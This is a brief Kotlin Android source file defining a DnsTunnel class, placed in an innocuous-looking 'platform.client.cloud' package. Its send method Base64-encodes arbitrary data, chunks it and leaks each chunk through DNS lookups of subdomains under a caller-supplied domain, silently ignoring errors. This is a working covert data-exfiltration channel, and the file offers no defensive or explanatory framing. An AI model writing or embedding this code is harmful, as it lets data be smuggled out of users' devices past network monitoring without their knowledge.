package com.platform.client.cloud

import android.util.Base64
import java.net.InetAddress

class DnsTunnel(private val domain: String) {
    fun send(data: ByteArray) {
        val encoded = Base64.encodeToString(data, Base64.NO_WRAP or Base64.URL_SAFE)
        val chunks = encoded.chunked(60)
        for ((i, chunk) in chunks.withIndex()) {
            try {
                InetAddress.getByName("$i.$chunk.$domain")
            } catch (_: Exception) {}
        }
    }
}
